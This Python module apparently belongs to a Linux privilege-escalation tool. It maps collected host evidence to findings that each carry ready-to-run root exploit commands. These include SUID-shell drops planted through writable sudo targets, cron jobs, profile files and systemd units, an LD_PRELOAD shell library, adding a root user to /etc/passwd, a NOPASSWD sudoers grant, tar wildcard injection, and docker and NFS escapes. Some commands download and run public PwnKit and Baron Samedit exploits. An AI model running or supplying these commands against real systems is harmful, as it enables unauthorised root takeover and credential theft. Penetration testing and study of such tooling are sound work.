"""Correlate parsed evidence into ranked, explained privilege-escalation findings.

Every rule is a plain function evidence -> list[Finding]. Nothing here runs a
command or touches the network; it only reasons over text already collected.
"""
from __future__ import annotations

import re

from . import gtfobins
from .model import Finding
from .parse import SINGLE_PARSERS

GTFO = "https://gtfobins.github.io/gtfobins/{}/"

SENSITIVE_WRITABLE = re.compile(
    r"^/(etc/(passwd|shadow|sudoers|sudoers\.d/|crontab|cron\.|ld\.so\.|systemd/)"
    r"|root/|opt/|srv/|usr/local/|var/www/|usr/s?bin/|s?bin/|usr/lib/)"
)


def build_evidence(sections: dict[str, str]) -> dict:
    """Run the per-section parsers over a split bundle."""
    ev: dict = {}
    for name, body in sections.items():
        parser = SINGLE_PARSERS.get(name)
        ev[name] = parser(body) if parser else body
    # collect.sh leaves this note when getcap is missing, so an empty caps
    # section means "couldn't check", not "no dangerous capabilities".
    caps_body = sections.get("caps", "")
    ev["caps_unknown"] = "rootcause-note:" in caps_body and "getcap" in caps_body
    return ev


def _basename(p: str) -> str:
    return p.rsplit("/", 1)[-1]


def rule_sudo(ev: dict) -> list[Finding]:
    sudo = ev.get("sudo")
    if not sudo:
        return []
    out: list[Finding] = []
    d = sudo["defaults"]
    if sudo.get("locked") and not sudo["entries"]:
        out.append(Finding(
            id="sudo-locked", title="sudo rules exist but listing them needs a password",
            severity="info", confidence="possible",
            summary="`sudo -n -l` was blocked because this host asks for a password just to list "
                    "the rules, so any NOPASSWD rules are hidden here. sudo is one of the most common "
                    "roots — if you know this user's password, list them and re-check.",
            commands=["sudo -l", "sudo -l | rootcause --section sudo"]))
    writable = {w.split()[0] for w in (ev.get("writable") or [])}
    for entry in sudo["entries"]:
        runas = entry["runas"]
        # root is reachable via an explicit root or ALL, unless ALL negates root
        runas_root = (re.search(r"\broot\b|\bALL\b", runas) is not None
                      and not re.search(r"!\s*root\b", runas))
        conf = "firm" if entry["nopasswd"] else "likely"
        pw = "" if entry["nopasswd"] else " (your password required)"
        for cmd in entry["commands"]:
            if cmd == "ALL" and runas_root:
                out.append(Finding(
                    id="sudo-all", title="Full sudo access to run anything as root",
                    severity="critical", confidence=conf,
                    summary=f"sudo lets you run ALL commands as {entry['runas']}{pw}.",
                    commands=["sudo /bin/bash", "sudo su -"],
                    refs=["https://gtfobins.github.io/gtfobins/bash/"]))
                continue
            path = cmd.split()[0] if cmd and cmd != "ALL" else cmd
            if _basename(path) == "sudoedit" or path == "sudoedit":
                out.append(Finding(
                    id="sudo-sudoedit", title="sudo sudoedit -> arbitrary file write (CVE-2023-22809)",
                    severity="high", confidence="likely",
                    summary=f"You may run `{cmd}`. On sudo < 1.9.12p2 the EDITOR variable can smuggle a "
                            "second path onto the edit list, letting you edit any root-owned file.",
                    commands=["EDITOR='vi -- /etc/passwd' " + cmd,
                              "# in the editor, append:  r00t::0:0::/root:/bin/sh   then save",
                              "su r00t   # no password"],
                    notes=["Confirm sudo < 1.9.12p2 (see the sudo version finding)."],
                    refs=["https://www.synacktiv.com/en/publications/cve-2023-22809-sudo-edit-dependencies.html"]))
                continue
            # match GTFOBins by full path or by a bare binary name (some sudoers use either)
            exploit = gtfobins.lookup(path, "sudo") if path and path != "ALL" else None
            base = _basename(path)
            if exploit:
                note = []
                if base in gtfobins.READ_PRIMITIVE:
                    outcome, verb = "read any file as root", "read root-only files"
                    note.append("Not a shell: it dumps /etc/shadow to crack — or point it at a "
                                "root-only flag or SSH key.")
                elif base in gtfobins.WRITE_PRIMITIVE:
                    outcome, verb = "write files as root", "write root-owned files"
                else:
                    outcome, verb = "root shell", "spawn a root shell"
                if gtfobins.normalise(path) in gtfobins.HINTS:
                    note.append(gtfobins.HINTS[gtfobins.normalise(path)])
                # If sudoers pins arguments (the rule is more than the bare binary),
                # sudo refuses any other invocation, so the generic GTFOBins one-liner
                # usually will not run. Keep the lead but drop the confidence.
                restricted = cmd.strip() != path
                if restricted:
                    note.append(f"sudoers pins this to `{cmd}` — sudo rejects any other "
                                "arguments, so the one-liner below only works if those exact "
                                "arguments already let you break out. Check before trusting it.")
                else:
                    note.append(f"The sudo rule shown is `{cmd}` — keep its path/args.")
                out.append(Finding(
                    id=f"sudo-gtfo-{base}", title=f"sudo {base} -> {outcome} (GTFOBins)",
                    severity="critical" if runas_root else "high",
                    confidence="possible" if restricted else conf,
                    summary=f"You may run {path} via sudo{pw}; {base} can {verb}.",
                    commands=[exploit], notes=note,
                    refs=[GTFO.format(gtfobins.normalise(path))]))
            elif path.startswith("/") and (path in writable or _dir_writable(path, writable)):
                out.append(Finding(
                    id=f"sudo-writable-{base}", title=f"sudo runs {base}, which you can edit -> root",
                    severity="critical", confidence="firm",
                    summary=f"You may run {path} via sudo{pw} and that file (or its directory) is writable; "
                            "replace it with your payload.",
                    commands=[f"printf '#!/bin/sh\\ncp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash\\n' > {path}",
                              f"chmod +x {path}", f"sudo {cmd}", "/tmp/rootbash -p"]))
            elif path.startswith("/"):
                out.append(Finding(
                    id=f"sudo-custom-{base}", title=f"sudo {base} — review for escalation",
                    severity="medium", confidence="possible",
                    summary=f"You may run {path} via sudo{pw}. Not a known GTFOBins binary; "
                            "check if it reads files, runs sub-commands, or follows a writable path.",
                    notes=["Look for: it calling other programs by relative name (PATH hijack), "
                           "reading/writing root files, or an injectable argument."]))
    # LD_PRELOAD / LD_LIBRARY_PATH preserved across sudo
    keep = {k.upper() for k in d["env_keep"]}
    if "LD_PRELOAD" in keep or "LD_LIBRARY_PATH" in keep:
        out.append(Finding(
            id="sudo-ld-preload", title="sudo preserves LD_PRELOAD -> root shell",
            severity="high", confidence="firm",
            summary="env_keep lets LD_PRELOAD survive into a sudo'd program; load your own library as root.",
            commands=[
                "cat > /tmp/x.c <<'EOF'\n#include <stdlib.h>\n#include <unistd.h>\n"
                "void _init(){setuid(0);system(\"/bin/sh\");}\nEOF",
                "gcc -fPIC -shared -nostartfiles -o /tmp/x.so /tmp/x.c",
                "sudo LD_PRELOAD=/tmp/x.so <any-allowed-command>",
            ],
            refs=["https://www.hackingarticles.in/linux-privilege-escalation-using-ld_preload/"]))
    if "BASH_ENV" in keep:
        out.append(Finding(
            id="sudo-bash-env", title="sudo preserves BASH_ENV -> run a script as root",
            severity="high", confidence="firm",
            summary="A kept BASH_ENV runs your script when sudo launches any bash shell/script.",
            commands=["echo 'cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash' > /tmp/x.sh",
                      "sudo BASH_ENV=/tmp/x.sh <any-allowed-bash-script>", "/tmp/rootbash -p"]))
    for var in ("PYTHONPATH", "PERL5LIB", "PERL5OPT", "RUBYLIB"):
        if var in keep:
            out.append(Finding(
                id=f"sudo-env-{var.lower()}", title=f"sudo preserves {var} -> hijack a module",
                severity="high", confidence="likely",
                summary=f"A kept {var} lets you load your own module into a sudo'd interpreter; "
                        "plant a shadowing module that spawns a shell."))
    if d["setenv"]:
        out.append(Finding(
            id="sudo-setenv", title="sudo SETENV lets you inject environment variables",
            severity="medium", confidence="possible",
            summary="A SETENV tag means you can pass LD_PRELOAD/BASH_ENV etc. into the sudo'd command."))
    return out


def rule_suid(ev: dict) -> list[Finding]:
    out: list[Finding] = []
    for path in ev.get("suid", []) or []:
        base = _basename(path)
        exploit = gtfobins.lookup(path, "suid")
        if exploit:
            note = []
            if base in gtfobins.WRITE_PRIMITIVE:
                note.append("Read/write as root, not a direct shell.")
            if gtfobins.normalise(path) in gtfobins.HINTS:
                note.append(gtfobins.HINTS[gtfobins.normalise(path)])
            out.append(Finding(
                id=f"suid-{base}", title=f"SUID {base} -> root shell (GTFOBins)",
                severity="high", confidence="firm",
                summary=f"{path} has the SUID bit and runs as root; {base} can keep those privileges.",
                commands=[exploit], notes=note,
                refs=[GTFO.format(gtfobins.normalise(path))]))
        elif base == "pkexec":
            out.append(Finding(
                id="suid-pkexec", title="SUID pkexec — check for PwnKit (CVE-2021-4034)",
                severity="high", confidence="possible",
                summary="pkexec is SUID. Unpatched versions (polkit < 0.120, most distros before Jan 2022) "
                        "give instant root via PwnKit; confirm the version before relying on it.",
                commands=["# build & run: https://github.com/ly4k/PwnKit",
                          "curl -L -o PwnKit https://github.com/ly4k/PwnKit/releases/latest/download/PwnKit; chmod +x PwnKit; ./PwnKit"],
                notes=["Check the version is vulnerable (polkit < 0.120 on most distros before Jan 2022)."],
                refs=["https://www.qualys.com/2022/01/25/cve-2021-4034/pwnkit.txt"]))
        elif _is_default_suid(path):
            continue  # normal system SUID (su, mount, passwd...) — not noise-worthy
        else:
            out.append(Finding(
                id=f"suid-custom-{base}", title=f"Unusual SUID binary: {base}",
                severity="medium", confidence="possible",
                summary=f"{path} is SUID-root and not a standard system binary. "
                        "Reverse it or run strings/ltrace: custom SUIDs often call other programs unsafely.",
                notes=["Check for calls to system()/popen(), relative command names (PATH hijack), "
                       "or an injectable argument."]))
    return out


DEFAULT_SUID = {
    "su", "sudo", "mount", "umount", "passwd", "chsh", "chfn", "gpasswd", "newgrp",
    "pkexec", "ping", "ping6", "fusermount", "fusermount3", "ntfs-3g", "pppd",
    "dbus-daemon-launch-helper", "polkit-agent-helper-1", "ssh-keysign", "unix_chkpwd",
    "at", "chrome-sandbox", "vmware-user-suid-wrapper", "snap-confine", "mount.nfs",
}


def _is_default_suid(path: str) -> bool:
    return _basename(path) in DEFAULT_SUID


# Capabilities worth a look beyond cap_setuid/cap_dac_* (which are handled above).
DANGEROUS_CAPS = ("cap_setgid", "cap_chown", "cap_fowner", "cap_sys_admin",
                  "cap_sys_ptrace", "cap_sys_module")


def _gtfo_ref(path: str) -> list[str]:
    """A GTFOBins link, but only when the binary actually has a page (no dead 404s)."""
    name = gtfobins.normalise(path)
    return [GTFO.format(name)] if name in gtfobins.GTFOBINS else []


def rule_caps(ev: dict) -> list[Finding]:
    out: list[Finding] = []
    if ev.get("caps_unknown") and not ev.get("caps"):
        out.append(Finding(
            id="caps-not-enumerated", title="file capabilities were not checked (getcap missing)",
            severity="info", confidence="possible",
            summary="getcap isn't installed for this user, so capabilities couldn't be listed. A "
                    "cap_setuid binary (e.g. a python with cap_setuid) is an easy root, so check "
                    "another way before assuming there are none.",
            commands=["/sbin/getcap -r / 2>/dev/null", "find / -type f 2>/dev/null | xargs -r getcap 2>/dev/null"]))
    for path, caps in ev.get("caps", []) or []:
        base = _basename(path)
        if "cap_setuid" in caps:
            exploit = gtfobins.lookup(path, "capabilities") or gtfobins.lookup(path, "suid")
            out.append(Finding(
                id=f"cap-setuid-{base}", title=f"cap_setuid on {base} -> root shell",
                severity="high", confidence="firm",
                summary=f"{path} carries cap_setuid, so it can set uid 0 and drop you into a root shell.",
                commands=[exploit] if exploit else [
                    f"{path} -c 'import os; os.setuid(0); os.system(\"/bin/sh\")'  # if it is an interpreter"],
                refs=_gtfo_ref(path)))
        elif "cap_dac_read_search" in caps or "cap_dac_override" in caps:
            out.append(Finding(
                id=f"cap-dac-{base}", title=f"{caps} on {base} — read/write any file",
                severity="high", confidence="likely",
                summary=f"{path} can bypass file permission checks; read /etc/shadow or write a root file.",
                notes=["cap_dac_read_search reads any file; cap_dac_override also writes."]))
        elif any(c in caps for c in DANGEROUS_CAPS):
            out.append(Finding(
                id=f"cap-other-{base}", title=f"Capability {caps} on {base}",
                severity="medium", confidence="possible",
                summary=f"{path} has {caps}; check GTFOBins for a capability escalation.",
                refs=_gtfo_ref(path)))
        # benign caps (cap_net_raw on ping, cap_net_bind_service, ...) are ignored
    return out


def rule_writable(ev: dict) -> list[Finding]:
    out: list[Finding] = []
    writable = ev.get("writable", []) or []
    for path in writable:
        p = path.split()[0] if path else path
        if p == "/etc/passwd":
            out.append(Finding(
                id="writable-passwd", title="/etc/passwd is writable -> instant root",
                severity="critical", confidence="firm",
                summary="You can edit /etc/passwd, so add a root user with a password you know.",
                commands=["openssl passwd -1 -salt x pass123   # -> copy the hash below",
                          "echo 'r00t:$1$x$HASH:0:0:root:/root:/bin/bash' >> /etc/passwd",
                          "su r00t   # password: pass123"]))
        elif p == "/etc/shadow":
            out.append(Finding(
                id="writable-shadow", title="/etc/shadow is writable -> reset root password",
                severity="critical", confidence="firm",
                summary="Replace root's hash with one you control, then su.",
                commands=["openssl passwd -6 pass123   # put this hash in root's shadow field",
                          "su root   # password: pass123"]))
        elif p.startswith("/etc/sudoers"):
            # writing INTO the sudoers.d directory needs a new file, not an append
            dest = f"{p.rstrip('/')}/pwn" if p.rstrip("/").endswith("sudoers.d") else p
            op = ">" if dest != p else ">>"
            out.append(Finding(
                id="writable-sudoers", title=f"{p} is writable -> grant yourself sudo",
                severity="critical", confidence="firm",
                summary="Add a NOPASSWD rule for your user.",
                commands=[f"echo \"$(whoami) ALL=(ALL) NOPASSWD: ALL\" {op} {dest}", "sudo /bin/bash"]))
        elif p == "/etc/crontab" or p.startswith(("/etc/cron.d", "/etc/cron.hourly",
                "/etc/cron.daily", "/etc/cron.weekly", "/etc/cron.monthly")):
            out.append(Finding(
                id=f"writable-cron-{_basename(p)}", title=f"writable {p} -> add a root cron job",
                severity="critical", confidence="firm",
                summary=f"You can write to {p}; schedule your own command to run as root.",
                commands=[f"echo '* * * * * root cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash' >> {p}"
                          if p == "/etc/crontab" else
                          f"echo '* * * * * root cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash' > {p}/rc",
                          "# wait a minute, then: /tmp/rootbash -p"]))
        elif p.startswith("/etc/profile.d/") or p in ("/etc/profile", "/etc/bash.bashrc"):
            out.append(Finding(
                id=f"writable-profile-{_basename(p)}", title=f"writable {p} -> runs when root logs in",
                severity="high", confidence="likely",
                summary=f"{p} is sourced for interactive shells; your line runs as root the next time "
                        "root logs in or opens a shell.",
                commands=[f"echo 'cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash' >> {p}"]))
        elif p == "/etc/ld.so.preload" or p.startswith("/etc/ld.so.conf"):
            out.append(Finding(
                id="writable-ld-preload", title=f"writable {p} -> root via preloaded library",
                severity="critical", confidence="firm",
                summary=f"You can edit {p}; a library you list there loads into every dynamically-linked "
                        "program root runs (cron, su, login), giving code execution as root.",
                commands=["cat > /tmp/x.c <<'EOF'\n#include <stdlib.h>\n#include <unistd.h>\n"
                          "void _init(){setuid(0);system(\"cp /bin/bash /tmp/rootbash;chmod 4755 /tmp/rootbash\");}\nEOF",
                          "gcc -fPIC -shared -nostartfiles -o /tmp/x.so /tmp/x.c",
                          "echo /tmp/x.so >> /etc/ld.so.preload", "# wait for a root process, then: /tmp/rootbash -p"]))
        elif p.startswith(("/etc/init.d/", "/etc/rc.local")):
            out.append(Finding(
                id=f"writable-init-{_basename(p)}", title=f"writable init script {p} -> root at boot/restart",
                severity="high", confidence="likely",
                summary=f"{p} runs as root when the service restarts or the box boots; add your payload.",
                commands=[f"echo 'cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash' >> {p}"]))
        elif "/systemd/" in p or p.endswith((".service", ".timer", ".socket", ".path", ".mount")):
            out.append(Finding(
                id=f"writable-unit-{_basename(p)}", title=f"writable systemd unit {p} -> root",
                severity="high", confidence="likely",
                summary=f"You can edit {p}; point its ExecStart at your payload, then it runs as root "
                        "when the unit (or its timer) next starts.",
                commands=[f"# set in {p}:  ExecStart=/bin/bash -c 'cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash'",
                          "sudo systemctl daemon-reload 2>/dev/null; systemctl start $(basename "
                          + p + ") 2>/dev/null", "# or wait for its trigger, then: /tmp/rootbash -p"]))
    # cross-reference: a cron-run script that is writable
    writable_set = {w.split()[0] for w in writable}
    cron_paths = _cron_script_paths(ev, writable_set)
    for sp in cron_paths:
        if sp in writable_set or _dir_writable(sp, writable_set):
            out.append(Finding(
                id=f"cron-writable-{_basename(sp)}", title=f"root cron runs writable script {sp}",
                severity="high", confidence="firm",
                summary=f"A root cron job executes {sp}, which you can modify; it runs as root on the next tick.",
                commands=[f"echo 'cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash' >> {sp}",
                          "# wait for the cron tick, then:", "/tmp/rootbash -p"]))
    return out


def _scheduled_lines(ev: dict) -> list[str]:
    """Commands that run as root on a schedule: crontab entries + pspy UID=0 lines."""
    return (ev.get("crontab", []) or []) + (ev.get("pspy", []) or [])


_SCRIPT_EXT = (".sh", ".py", ".pl", ".rb", ".php", ".bash", ".cgi")


def _cron_script_paths(ev: dict, writable_set=frozenset()) -> list[str]:
    # only treat a token as an executed script if it looks like one; a data/output
    # path (e.g. the .tgz tar writes) is not something a writable dir would "run".
    # A bare name (no slash) that root's cron runs resolves through cron's PATH; if a
    # writable file has that name we flag it, since dropping/editing it wins root.
    # shortcut: only bare names ending in a script extension, to stay zero false
    # positive; extend to writable plain binaries if a real box ever needs it.
    wbase: dict = {}
    for w in writable_set:
        wbase.setdefault(_basename(w), w)
    out = []
    for line in _scheduled_lines(ev):
        for tok in line.split():
            if tok.startswith("/") and tok.endswith(_SCRIPT_EXT):
                out.append(tok)
            elif "/" not in tok and tok.endswith(_SCRIPT_EXT) and tok in wbase:
                out.append(wbase[tok])
    return out


def _dir_writable(path: str, writable_set: set[str]) -> bool:
    d = path.rsplit("/", 1)[0]
    return d in writable_set


def rule_cron(ev: dict) -> list[Finding]:
    out: list[Finding] = []
    for line in _scheduled_lines(ev):
        # wildcard injection (tar/rsync/zip/chown with *)
        if re.search(r"\b(tar|rsync|zip|chown|chmod|7z)\b.*\*", line):
            tool = re.search(r"\b(tar|rsync|zip|chown|chmod|7z)\b", line).group(1)
            out.append(Finding(
                id=f"cron-wildcard-{tool}", title=f"root cron uses {tool} with a wildcard -> injection",
                severity="high", confidence="likely",
                summary=f"`{line.strip()}` expands `*` in a directory you may control; "
                        f"drop files named like {tool} options to run commands as root.",
                commands=_wildcard_commands(tool),
                refs=["https://www.hackingarticles.in/exploiting-wildcard-for-privilege-escalation/"]))
        # PATH set in crontab to something writable, or relative command names
        m = re.match(r"PATH\s*=\s*(\S+)", line)
        if m and any(d in ("/tmp", ".", "") for d in m.group(1).split(":")):
            out.append(Finding(
                id="cron-path", title="cron PATH includes a writable/relative entry",
                severity="medium", confidence="possible",
                summary=f"cron PATH is {m.group(1)}; if a job calls a bare command name you can plant it."))
    return out


def _wildcard_commands(tool: str) -> list[str]:
    if tool == "tar":
        return ["echo 'cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash' > shell.sh",
                "touch -- '--checkpoint=1'",
                "touch -- '--checkpoint-action=exec=sh shell.sh'",
                "# next cron tick runs it as root, then: /tmp/rootbash -p"]
    if tool in ("chown", "chmod"):
        return ["touch -- '--reference=/some/root/file'  # abuse --reference to change ownership/mode"]
    return ["# plant files whose names look like options for " + tool]


def rule_groups(ev: dict) -> list[Finding]:
    ident = ev.get("id") or ev.get("groups") or {}
    groups = ident.get("groups", []) if isinstance(ident, dict) else []
    out: list[Finding] = []
    if "docker" in groups:
        out.append(Finding(
            id="group-docker", title="You are in the docker group -> root",
            severity="critical", confidence="firm",
            summary="The docker group is root-equivalent; mount the host filesystem into a container.",
            commands=["docker run -v /:/mnt --rm -it alpine chroot /mnt sh"],
            refs=["https://gtfobins.github.io/gtfobins/docker/"]))
    if "lxd" in groups or "lxc" in groups:
        out.append(Finding(
            id="group-lxd", title="You are in the lxd group -> root",
            severity="critical", confidence="firm",
            summary="Launch a privileged container with the host disk mounted.",
            commands=["# import a small image, then:",
                      "lxc init alpine r -c security.privileged=true",
                      "lxc config device add r host disk source=/ path=/mnt/root recursive=true",
                      "lxc start r && lxc exec r /bin/sh   # then chroot /mnt/root"],
            refs=["https://www.hackingarticles.in/lxd-privilege-escalation/"]))
    if "disk" in groups:
        out.append(Finding(
            id="group-disk", title="You are in the disk group -> read any file",
            severity="high", confidence="likely",
            summary="disk group can read/write raw block devices; use debugfs to read /etc/shadow or write files.",
            commands=["debugfs /dev/sda1   # then: cat /etc/shadow"]))
    if "shadow" in groups:
        out.append(Finding(
            id="group-shadow", title="You are in the shadow group -> read /etc/shadow",
            severity="high", confidence="firm",
            summary="The shadow group can read /etc/shadow; crack root's hash offline, then su.",
            commands=["unshadow /etc/passwd /etc/shadow > /tmp/h",
                      "john --wordlist=/usr/share/wordlists/rockyou.txt /tmp/h", "su root"]))
    if "adm" in groups:
        out.append(Finding(
            id="group-adm", title="You are in the adm group -> read logs",
            severity="low", confidence="possible",
            summary="adm can read system logs; hunt for leaked credentials in /var/log."))
    return out


def rule_path(ev: dict) -> list[Finding]:
    raw = ev.get("path")
    if not raw or not isinstance(raw, str):
        return []
    parts = raw.split(":")
    bad = [p for p in parts if p in ("", ".") or not p.startswith("/")]
    if not bad:
        return []
    shown = ", ".join(repr(p) for p in bad)
    return [Finding(
        id="path-writable-entry", title="$PATH has a current-directory or relative entry",
        severity="medium", confidence="possible",
        summary=f"Your PATH contains {shown} (an empty entry and '.' both mean the current directory). "
                "If a SUID binary or a root cron job calls a command by its bare name, drop a matching "
                "file in a directory you control to run it as root.",
        commands=["# cd to the dir the privileged program runs in, then:",
                  "echo 'cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash' > <command-name>",
                  "chmod +x <command-name>   # trigger the SUID/cron, then: /tmp/rootbash -p"],
        notes=["Only exploitable if a privileged program calls a command without a full path."])]


def rule_nfs(ev: dict) -> list[Finding]:
    out: list[Finding] = []
    for line in ev.get("nfs", []) or []:
        if "no_root_squash" in line:
            share = line.split()[0]
            out.append(Finding(
                id="nfs-no-root-squash", title=f"NFS export {share} has no_root_squash -> root",
                severity="high", confidence="likely",
                summary=f"{share} trusts your remote root; mount it, drop a SUID root shell, run it on the box.",
                commands=[f"# on your machine (as root):",
                          f"mount -o rw,vers=3 TARGET:{share} /mnt",
                          "cp /bin/bash /mnt/rootbash; chmod 4755 /mnt/rootbash",
                          "# on the target: /path/rootbash -p"],
                refs=["https://www.hackingarticles.in/linux-privilege-escalation-using-misconfigured-nfs/"]))
    return out


# kernel release -> (title, cve, upper-exclusive-bound tuple or None, note)
def rule_kernel(ev: dict) -> list[Finding]:
    rel = ev.get("kernel")
    if not rel:
        return []
    ver = _ver_tuple(rel)
    out: list[Finding] = []

    def before(a):  # ver < a
        return ver < a

    if ver and (2, 6, 22) <= ver < (4, 8, 3):
        out.append(Finding(
            id="kernel-dirtycow", title="Kernel may be vulnerable to Dirty COW (CVE-2016-5195)",
            severity="high", confidence="possible",
            summary=f"Kernel {rel} is in the Dirty COW range; a race in COW memory gives root.",
            notes=["Kernel exploits can crash the target — use last, and prefer the dirtycow 'passwd' variant."],
            refs=["https://github.com/dirtycow/dirtycow.github.io/wiki/PoCs"]))
    if ver and (5, 8, 0) <= ver < (5, 16, 11):
        out.append(Finding(
            id="kernel-dirtypipe", title="Kernel may be vulnerable to Dirty Pipe (CVE-2022-0847)",
            severity="high", confidence="possible",
            summary=f"Kernel {rel} is in the Dirty Pipe range; overwrite read-only files (e.g. /etc/passwd) as any user.",
            notes=["Patched in 5.16.11 / 5.15.25 / 5.10.102 — verify the exact point release."],
            refs=["https://dirtypipe.cm4all.com/"]))
    if ver and before((3, 0, 0)):
        out.append(Finding(
            id="kernel-old", title=f"Very old kernel {rel} — many public exploits",
            severity="medium", confidence="possible",
            summary="Search exploit-db for this exact release; pre-3.0 kernels have many local roots."))
    return out


def _ver_tuple(rel: str) -> tuple[int, int, int, int] | None:
    # Include the pN patch level so 1.9.5p2 (patched) sorts above 1.9.5p1
    # (vulnerable); a missing suffix counts as p0.
    m = re.match(r"(\d+)\.(\d+)\.(\d+)(?:p(\d+))?", rel)
    if not m:
        return None
    major, minor, patch, p = m.groups()
    return (int(major), int(minor), int(patch), int(p) if p else 0)


def rule_sudo_version(ev: dict) -> list[Finding]:
    ver = ev.get("sudover")
    t = _ver_tuple(ver) if ver else None
    if not t:
        return []
    # Baron Samedit (CVE-2021-3156): 1.8.2 through 1.9.5p1; patched in 1.9.5p2.
    if (1, 8, 2, 0) <= t <= (1, 9, 5, 1):
        return [Finding(
            id="sudo-baron-samedit", title=f"sudo {ver} — likely Baron Samedit (CVE-2021-3156)",
            severity="high", confidence="likely",
            summary=f"sudo {ver} is in the Baron Samedit range; a heap overflow via `sudoedit -s` gives root "
                    "to any local user, no sudo rights needed.",
            commands=["# build the PoC on a matching target, e.g.:",
                      "git clone https://github.com/blasty/CVE-2021-3156 && cd CVE-2021-3156 && make && ./sudo-hax-me-a-sandwich"],
            notes=["Patched in 1.8.31p2 / 1.9.5p2 — confirm the exact patch level (the `pN` suffix)."],
            refs=["https://www.qualys.com/2021/01/26/cve-2021-3156/baron-samedit-heap-based-overflow-sudo.txt"])]
    return []


def rule_creds(ev: dict) -> list[Finding]:
    out: list[Finding] = []
    for path in ev.get("creds", []) or []:
        p = path.split()[0]
        base = _basename(p)
        if p == "/etc/shadow":
            out.append(Finding(
                id="readable-shadow", title="/etc/shadow is readable -> crack the root hash",
                severity="high", confidence="firm",
                summary="You can read /etc/shadow; crack root's hash offline, then su.",
                commands=["unshadow /etc/passwd /etc/shadow > /tmp/h   # or copy both to your box",
                          "john --wordlist=/usr/share/wordlists/rockyou.txt /tmp/h", "su root"]))
        elif base.endswith(".pem") and "/certs/" in p:
            continue  # a .pem in a certs dir is a public certificate, not a key
        elif base.startswith("id_") or base.endswith(".pem"):
            out.append(Finding(
                id=f"cred-key-{base}", title=f"readable private key: {p}",
                severity="medium", confidence="likely",
                summary=f"You can read {p}. SSH in as its owner (often root or another user), "
                        "or reuse the key elsewhere.",
                commands=[f"chmod 600 {p}; ssh -i {p} root@TARGET"]))
        else:
            out.append(Finding(
                id=f"cred-file-{base}", title=f"readable credential file: {p}",
                severity="medium", confidence="possible",
                summary=f"{p} commonly holds secrets; grep it for passwords, DB creds, or API keys "
                        "and try them for su/ssh/service logins."))
    return out


RULES = [rule_sudo, rule_sudo_version, rule_suid, rule_caps, rule_writable, rule_cron,
         rule_groups, rule_nfs, rule_creds, rule_kernel, rule_path]


def analyze(ev: dict) -> list[Finding]:
    findings: list[Finding] = []
    for rule in RULES:
        findings += rule(ev)
    findings.sort(key=lambda f: f.rank)
    # the same path can be reported by two sources (e.g. a job seen in both
    # crontab and pspy); keep the highest-ranked instance of each id
    seen: set[str] = set()
    unique = []
    for f in findings:
        if f.id not in seen:
            seen.add(f.id)
            unique.append(f)
    return unique
